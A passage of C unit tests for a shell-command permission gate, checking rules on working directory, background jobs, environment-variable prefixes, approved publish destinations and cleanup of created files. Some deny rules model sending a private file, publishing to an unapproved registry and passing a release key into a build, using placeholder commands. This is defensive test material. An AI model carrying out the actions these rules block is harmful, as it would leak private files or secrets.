  check(gate, "demo_sender send file=public", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict != SG_VERDICT_ALLOW); /* Model is not permission. */
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *broad = command_policy("demo_sender inspect *");
  CHECK(sg_gate_add_policy_borrowed(gate, broad, SG_VERDICT_ALLOW) == SG_OK);
  prefix[0] = command[0] = 'Z';
  model.argument = 1;
  check(gate, "demo_sender send file=private", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        105);
  check(gate, "demo_sender send file=public", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate, "demo_sender send file=memory", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate, "demo_sender inspect file=private", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 105);
  CHECK(result.verdict == SG_VERDICT_REVIEW);
  CHECK(result.subcommands[0].verdict == SG_VERDICT_ALLOW);
  check(gate, "chmod 0640 private", SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.operand_model = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.operand_model = &model;
  rule.first.kind = SG_EFFECT_FILE_OUTPUT;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  check(gate, "demo_sender send file=private", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        105);
  sg_gate_free(gate);
  st_policy_free(broad);
  st_policy_free(shape);
}

static void test_context_opcodes(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *clean = command_policy("clean");
  st_policy_t *cd = command_policy("cd /elsewhere");
  CHECK(sg_gate_add_policy_borrowed(gate, clean, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, cd, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 111,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_CWD_IS_NOT,
                .path = "/project",
                .path_length = sizeof("/project") - 1,
                .owner_policy = clean},
      .action = SG_EFFECT_DENY_IF,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "clean", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate, "cd /elsewhere && clean", SG_EFFECT_MATCH, SG_VERDICT_DENY, 111);
  check(gate, "cd /elsewhere; clean", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);

  rule.first.kind = SG_EFFECT_CWD_IS;
  rule.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "clean", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate, "cd /elsewhere && clean", SG_EFFECT_MATCH, SG_VERDICT_DENY, 111);
  check(gate, "cd /elsewhere; clean", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 111);
  sg_deciding_policy_t origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_EFFECT &&
        origin.effect_rule_id == 111);
  check(gate, "cd /elsewhere && true", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CASE) == SG_OK);
  check(gate,
        "case a in a) cd /elsewhere || exit;;& b) cd /project;; "
        "a) clean;; esac",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 111);
  check(gate, "case a in a) true;;& b) cd /elsewhere;; a) clean;; esac",
        SG_EFFECT_NO_MATCH, 0, 0);

  check(gate,
        "case a in a) cd /elsewhere || exit;;& b) cd /project;; a) true;;& "
        "c) cd /project;; a) clean;; esac",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 111);

  rule.action = SG_EFFECT_RESTRICT_ON_MATCH;
  rule.first.kind = SG_EFFECT_CWD_IS_NOT;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cd /elsewhere; clean", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW,
        111);

  rule.action = SG_EFFECT_REQUIRE;
  rule.first = (sg_effect_clause_t){.kind = SG_EFFECT_FILE_READ};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.action = SG_EFFECT_DENY_IF;
  rule.first = (sg_effect_clause_t){.kind = SG_EFFECT_ASYNC_COMMAND,
                                    .owner_policy = clean};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "clean; true", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "clean &", SG_EFFECT_MATCH, SG_VERDICT_DENY, 111);
  check(gate, "{ clean; } & true", SG_EFFECT_MATCH, SG_VERDICT_DENY, 111);
  check(gate, "true & clean", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(cd);
  st_policy_free(clean);
}

static void test_child_environment_prefix(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("compile_unit");
  add_command_pattern(commands, "publish_release");
  add_command_pattern(commands, "verify");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *build = command_policy("compile_unit");
  char name[] = "RELEASE_KEY";
  sg_effect_rule_t rule = {
      .id = 135,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_PREFIX,
                .environment_name = name,
                .environment_name_length = sizeof("RELEASE_KEY") - 1,
                .owner_policy = build},
      .action = SG_EFFECT_DENY_IF,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  name[0] = 'X'; /* Installation copies the identifier. */
  sg_effect_result_t binding = check(gate, "RELEASE_KEY=fixture compile_unit",
                                     SG_EFFECT_MATCH, SG_VERDICT_DENY, 135);
  CHECK(result.subcommands[0].verdict == SG_VERDICT_ALLOW);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 135);
  CHECK(binding.first_edge < graph.edge_count);
  const shell_dep_edge_t *witness = &graph.edges[binding.first_edge];
  CHECK(witness->type == SHELL_EDGE_ENV && witness->to == binding.first_owner);
  CHECK(witness->flags == SHELL_DEP_EDGE_FLAG_ENV_PREFIX);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check(gate, "RELEASE_KEY= compile_unit", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        135);
  check(gate, "RELEASE_KEY+=fixture compile_unit", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 135);
  check(gate, "RELEASE_\\\nKEY=fixture compile_unit", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 135);
  check(gate, "{ RELEASE_KEY=fixture compile_unit; }", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 135);
  check(gate, "RELEASE_KEY=fixture publish_release; compile_unit",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "RELEASE_KEY=fixture; compile_unit", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "export RELEASE_KEY=fixture; compile_unit", SG_EFFECT_NO_MATCH, 0,
        0); /* Inherited export is outside this predicate, not proven absent. */
  check(gate, "OTHER_KEY=fixture compile_unit", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false && RELEASE_KEY=fixture compile_unit", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "RELEASE_KEY=fixture true; compile_unit", SG_EFFECT_NO_MATCH, 0,
        0);

  rule.first.environment_name = "9KEY";
  rule.first.environment_name_length = 4;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.environment_name = "RELEASE_KEY";
  rule.first.environment_name_length = sizeof("RELEASE_KEY") - 1;
  rule.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.owner_policy = build;
  rule.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  check(gate, "RELEASE_KEY=fixture compile_unit", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 135);

  /* Prefix observations do not make an otherwise modeled CFG opaque. */
  st_policy_t *verify = command_policy("verify");
  rule = (sg_effect_rule_t){
      .id = 136,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = build},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify && RELEASE_KEY=fixture compile_unit", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "verify; RELEASE_KEY=fixture compile_unit", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 136);
  sg_gate_free(gate);
  st_policy_free(verify);
  st_policy_free(build);
  st_policy_free(commands);
}

static void test_explicit_destination(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("pkgtool publish *");
  add_command_pattern(commands, "pkgtool publish");
  add_command_pattern(commands, "pkgtool publish --config default");
  add_command_pattern(commands, "pkgtool inspect *");
  add_command_pattern(commands, "inspect *");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *subject = command_policy("pkgtool publish *");
  add_command_pattern(subject, "pkgtool publish");
  add_command_pattern(subject, "pkgtool publish --config default");
  st_policy_t *shape = command_policy("pkgtool publish *");
  char expected[] = "https://internal.invalid/release";
  char prefix[] = "--registry=";
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("pkgtool"),
      .operand_prefix = {prefix, sizeof(prefix) - 1},
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 141,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_DESTINATION_IS,
                .destination = expected,
                .destination_length = sizeof(expected) - 1,
                .owner_policy = subject,
                .operand_model = &model},
      .action = SG_EFFECT_REQUIRE,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  expected[8] = 'X';
  prefix[2] = 'X';
  const char accepted[] =
      "pkgtool publish --registry='https://internal.invalid/release'";
  const char mismatch[] =
      "pkgtool publish --registry=https://other.invalid/release";
  check(gate, accepted, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  sg_effect_result_t blocked =
      check(gate, mismatch, SG_EFFECT_MATCH, SG_VERDICT_DENY, 141);
  CHECK(blocked.first_edge == UINT32_MAX);
  sg_deciding_policy_t deciding = sg_result_deciding_policy(&result);
  CHECK(deciding.kind == SG_DECIDING_POLICY_EFFECT &&
        deciding.effect_rule_id == 141);
  CHECK(graph.nodes[blocked.first_owner].type == SHELL_NODE_CMD);
  check(gate, "pkgtool publish", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 141);
  check(gate, "pkgtool publish default", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        141);
  check(gate, "pkgtool publish --config default", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 141);
  check(gate, "pkgtool publish --registry=", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        141);
  check(gate, "pkgtool publish --registry=\"$registry\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 141);
  check(gate, "pkgtool inspect --registry=https://other.invalid/release",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "inspect https://other.invalid/release", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate,
        "exit 0; pkgtool publish --registry=https://other.invalid/release",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "probe && pkgtool publish --registry=https://other.invalid/release",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 141);
  check(gate,
        "probe | pkgtool publish --registry=https://other.invalid/release",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 141);

  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.action = SG_EFFECT_REQUIRE;
  rule.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.owner_policy = subject;
  model.no_file = (sg_effect_operand_bytes_t)OPERAND_TEXT("default");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  check(gate, mismatch, SG_EFFECT_MATCH, SG_VERDICT_DENY, 141);
  /* The exact argv membership result is useful even if no operand could
   * be extracted. One borrowed match, not a second trie walk for scope. */
  rule.first.owner_policy = shape;
  expected[8] = 'i';
  prefix[2] = 'r';
  model.no_file = (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char shape_miss[] = "pkgtool inspect default";
  const char unusable[] = "pkgtool publish --registry=";
  const char *const probes[] = {shape_miss, unusable};
  const sg_effect_status_t outcomes[] = {SG_EFFECT_NO_MATCH, SG_EFFECT_UNKNOWN};
  for (size_t i = 0; i < sizeof(probes) / sizeof(*probes); ++i) {
    CHECK(shell_dep_graph_parse(probes[i], strlen(probes[i]), "/project", NULL,
                                &graph) == SHELL_DEP_OK);
    st_policy_stats_t before, after;
    st_policy_get_stats(shape, &before);
    sg_effect_result_t effect;
    CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &effect) ==
          SG_OK);
    st_policy_get_stats(shape, &after);
    CHECK(effect.status == outcomes[i]);
    CHECK(after.eval_count == before.eval_count + 1);
  }
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_cleanup_attempt(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("make_token *");
  add_command_pattern(commands, "clear_token *");
  add_command_pattern(commands, "clear_token --early *");
  add_command_pattern(commands, "clear_token --late *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true *");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "exec /app/worker");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *create = command_policy("make_token *");
  st_policy_t *clean = command_policy("clear_token *");
  const sg_effect_operand_model_t creator = {.shape_policy = create,
                                             .command =
                                                 OPERAND_TEXT("make_token"),
                                             .argument = 1};
  const sg_effect_operand_model_t cleanup = {.shape_policy = clean,
                                             .command =
                                                 OPERAND_TEXT("clear_token"),
                                             .argument = 1};
  sg_effect_rule_t rule = {
      .id = 142,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .path = "/project/scratch",
                .path_length = sizeof("/project/scratch") - 1,
                .owner_policy = create,
                .operand_model = &creator},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .path = "/project/scratch",
                 .path_length = sizeof("/project/scratch") - 1,
                 .owner_policy = clean,
                 .operand_model = &cleanup},
      .join = SG_EFFECT_JOIN_FILE,
      .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "make_token scratch && { if probe; then true; else false; fi;"
        " clear_token scratch; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "make_token scratch && { if probe; then exit 0; else true; fi;"
        " clear_token scratch; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  const char *const covered[] = {
      "clear_token scratch",
      "make_token other",
      "make_token scratch && clear_token ./scratch",
      ("make_token scratch && { if probe; then clear_token scratch; "
       "else clear_token /project/scratch; fi; }"),
      "make_token scratch && { ( builtin exit 0 <config ) || "
      "clear_token scratch; true; } && clear_token scratch",
      "make_token scratch && ( clear_token scratch )",
      "make_token scratch && { ( exit 0 ); clear_token scratch; }",
      "make_token scratch && { clear_token scratch; exit 0; }",
      "make_token scratch && ! clear_token scratch",
      "exit 0; make_token scratch",
      "false && make_token scratch",
      "make_token scratch && { true && clear_token scratch; }",
  };
  for (size_t i = 0; i < sizeof(covered) / sizeof(*covered); ++i)
    check(gate, covered[i], SG_EFFECT_NO_MATCH, 0, 0);

  const char *const unproved[] = {
      "make_token scratch",
      "make_token scratch && { false && clear_token scratch; }",
      "make_token scratch && { true <config && clear_token scratch; }",
      "make_token scratch && clear_token other",
      "make_token scratch && clear_token \"$token_path\"",
      "make_token \"$token_path\" && clear_token scratch",
      "clear_token scratch; make_token scratch",
      "make_token scratch && { if probe; then clear_token scratch; fi; }",
      "make_token scratch && clear_token scratch <config",
      ("make_token scratch && { if probe; then exit 0; "
       "else clear_token scratch; fi; }"),
      "make_token scratch && ( exit 0; clear_token scratch )",
      "make_token scratch && { ( exit 0 ) || clear_token scratch; }",
      "make_token scratch && exec /app/worker || clear_token scratch",
      "make_token scratch | clear_token scratch",
  };
  for (size_t i = 0; i < sizeof(unproved) / sizeof(*unproved); ++i) {
    sg_effect_result_t got =
        check(gate, unproved[i], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
    CHECK(graph.nodes[got.first_owner].cmd.token_lens[0] == 10);
    CHECK(
        !memcmp(graph.nodes[got.first_owner].cmd.tokens[0], "make_token", 10));
    CHECK(sg_result_deciding_policy(&result).effect_rule_id == 142);
  }

  CHECK(sg_gate_set_reject_mask(
            gate, SG_REJECT_MASK_DEFAULT &
                      ~(SHELL_FEAT_CONDITIONALS | SHELL_FEAT_ARITH)) == SG_OK);
  check(gate,
        "make_token scratch && { ! (( 1 )) >receipt || clear_token scratch; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "make_token scratch && { [[ -n ready ]] >receipt && clear_token "
        "scratch; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT) == SG_OK);

  rule.second.path = "/project/mismatch";
  rule.second.path_length = sizeof("/project/mismatch") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.second.path = rule.first.path;
  rule.second.path_length = rule.first.path_length;
  rule.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  check(gate, unproved[0], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  /* Both rules inspect the same flow. The uncovered result of the stricter
   * rule must not substitute for a later rule's distinct cut set. */
  st_policy_t *other = command_policy("clear_token other");
  sg_effect_operand_model_t other_cleanup = cleanup;
  other_cleanup.shape_policy = other;
  sg_effect_rule_t rules[2] = {rule, rule};
  rules[0].action = rules[1].action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT;
  rules[0].id = 143;
  rules[0].second.owner_policy = other;
  rules[0].second.operand_model = &other_cleanup;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "make_token scratch", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate, "make_token scratch && clear_token scratch", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 143);
  /* A second identical cut can reuse the closure; a different cut on the
   * same graph (the earlier cleanup) cannot borrow that proof. */
  st_policy_t *early = command_policy("clear_token --early *");
  st_policy_t *late = command_policy("clear_token --late *");
  sg_effect_operand_model_t early_cleanup = cleanup, late_cleanup = cleanup;
  early_cleanup.shape_policy = early;
  late_cleanup.shape_policy = late;
  early_cleanup.argument = late_cleanup.argument = 2;
  sg_effect_rule_t triples[3] = {rules[1], rules[1], rules[1]};
  for (size_t j = 0; j < 3; ++j) {
    triples[j].id = 160 + j;
    triples[j].second.owner_policy = j < 2 ? late : early;
    triples[j].second.operand_model = j < 2 ? &late_cleanup : &early_cleanup;
  }
  CHECK(sg_gate_set_effect_rules(gate, triples, 3) == SG_OK);
  check(gate,
        "clear_token --early scratch; make_token scratch; "
        "clear_token --late scratch",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 162);
  rule.action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT;
  rule.first.path = rule.second.path = NULL;
  rule.first.path_length = rule.second.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "make_token alpha; make_token beta; "
        "clear_token ./alpha; clear_token /project/beta",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "make_token alpha; make_token beta; clear_token alpha",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate, "make_token alpha; make_token beta; clear_token unknown",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate,
        "if probe; then make_token alpha && clear_token alpha; "
        "else make_token beta && clear_token beta; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then make_token alpha && clear_token beta; "
        "else make_token beta && clear_token alpha; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate,
        "make_token alpha && make_token beta && "
        "clear_token alpha; clear_token beta",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate, "make_token alpha && clear_token \"$path\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 142);
  check(gate, "make_token \"$path\" && clear_token alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 142);
  check(gate, "clear_token \"$path\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "make_token alpha | clear_token alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 142);
  check(gate, "make_token alpha && clear_token alpha <config",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate, "make_token alpha && { clear_token alpha; exit 0; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "make_token alpha && { if probe; then exit 0; "
        "else clear_token alpha; fi; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate, "make_token alpha && ! clear_token alpha", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "make_token alpha; clear_token alpha; make_token alpha",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate, "make_token alpha; make_token ./alpha; clear_token alpha",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "clear_token alpha; make_token alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 142);
  check(gate, "exit 0; make_token alpha", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_rule_t keyed_rules[] = {rule, rule, rule};
  keyed_rules[0].id = 164;
  keyed_rules[1].id = 165;
  keyed_rules[2].id = 166;
  for (unsigned j = 0; j < 3; ++j) {
    keyed_rules[j].second.owner_policy = j < 2 ? late : early;
    keyed_rules[j].second.operand_model =
        j < 2 ? &late_cleanup : &early_cleanup;
  }
  CHECK(sg_gate_set_effect_rules(gate, keyed_rules, 3) == SG_OK);
  check(gate,
        "clear_token --early alpha; clear_token --early beta; "
        "make_token alpha; make_token beta; "
        "clear_token --late beta; clear_token --late alpha",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 166);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 166);
  rule.first.path = "/project/alpha";
  rule.first.path_length = sizeof("/project/alpha") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.path = NULL;
  rule.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t missing_beta =
      check(gate, "make_token alpha; make_token beta; clear_token alpha",
            SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  const shell_dep_cmd_t *creator_cmd =
      &graph.nodes[missing_beta.first_owner].cmd;
  CHECK(creator_cmd->token_count == 2 && creator_cmd->token_lens[1] == 4 &&
        !memcmp(creator_cmd->tokens[1], "beta", 4));
  sg_effect_rule_t combined[] = {rule, rule};
  combined[1].id = 167;
  combined[1].second = (sg_effect_clause_t){0};
  combined[1].join = 0;
  combined[1].action = SG_EFFECT_REQUIRE_NO_FILE_RETRY;
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check(gate,
        "make_token alpha; make_token beta; "
        "clear_token beta; clear_token alpha",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "make_token alpha; make_token beta; make_token ./alpha; "
        "clear_token beta; clear_token alpha",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 167);
  check(gate, "make_token alpha; make_token beta; clear_token alpha",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  const char partial_creator[] = "make_token alpha && clear_token alpha";
  sg_effect_rule_t after_return = rule;
  after_return.action = SG_EFFECT_REQUIRE_CLEANUP_AFTER_CREATOR_RETURN;
  after_return.id = 168;
  const sg_effect_rule_t both_phases[] = {rule, after_return};
  CHECK(sg_gate_set_effect_rules(gate, both_phases, 2) == SG_OK);
  check(gate, partial_creator, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 168);
  check(gate,
        "if probe; then make_token alpha; clear_token alpha; "
        "else make_token beta; clear_token beta; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then make_token alpha; clear_token beta; "
        "else make_token beta; clear_token alpha; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);
  check(gate,
        "make_token alpha; if ! make_token beta; then clear_token beta; "
        "else true; fi; clear_token alpha",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 142);

  after_return.first.path = after_return.second.path = "/project/alpha";
  after_return.first.path_length = after_return.second.path_length =
      sizeof("/project/alpha") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &after_return, 1) == SG_OK);
  check(gate, partial_creator, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 168);
  check(gate, "make_token alpha; clear_token ./alpha", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "false && make_token alpha", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "make_token alpha || clear_token alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 168);
  check(gate, "make_token alpha; clear_token alpha <config", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 168);

  after_return.first.path = after_return.second.path = NULL;
  after_return.first.path_length = after_return.second.path_length = 0;
  after_return.first.kind = after_return.second.kind = SG_EFFECT_COMMAND_KEY;
  after_return.join = 0;
  CHECK(sg_gate_set_effect_rules(gate, &after_return, 1) == SG_OK);
  check(gate,
        "make_token alpha; make_token beta; clear_token beta; "
        "clear_token alpha",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "make_token alpha; clear_token ./alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 168);
  after_return.second = after_return.first;
  CHECK(sg_gate_set_effect_rules(gate, &after_return, 1) == SG_OK);
  check(gate, "make_token alpha", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 168);
  /* A cleaner with a possible nonzero return cuts the attempt proof,
   * but not the stricter proof. Exercise both cache keys in one evaluation. */
  sg_effect_rule_t success_rule = rule;
  success_rule.id = 169;
  success_rule.cleanup_requires_success = true;
  sg_effect_rule_t stop_modes[] = {rule, success_rule};
  CHECK(sg_gate_set_effect_rules(gate, stop_modes, 2) == SG_OK);
  check(gate, "make_token alpha && clear_token alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 169);
  st_policy_t *always = command_policy("true *");
  const sg_effect_operand_model_t always_clean = {
      .shape_policy = always,
      .command = OPERAND_TEXT("true"),
      .argument = 1,
  };
  success_rule.second.owner_policy = always;
  success_rule.second.operand_model = &always_clean;
  CHECK(sg_gate_set_effect_rules(gate, &success_rule, 1) == SG_OK);
  check(gate, "make_token alpha && ! true ./alpha", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "make_token alpha && true alpha <config", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 169);
  check(gate,
        "make_token alpha && make_token beta && { true alpha; true beta; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 169);
  check(gate, "make_token alpha; make_token beta; true alpha; true beta",
        SG_EFFECT_NO_MATCH, 0, 0);
  /* A raw success shared by creator and cleaner never discharges its
   * own obligation. Cover the singleton and multi-key proof engines. */
  success_rule.first = success_rule.second;
  CHECK(sg_gate_set_effect_rules(gate, &success_rule, 1) == SG_OK);
  check(gate, "true alpha", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 169);
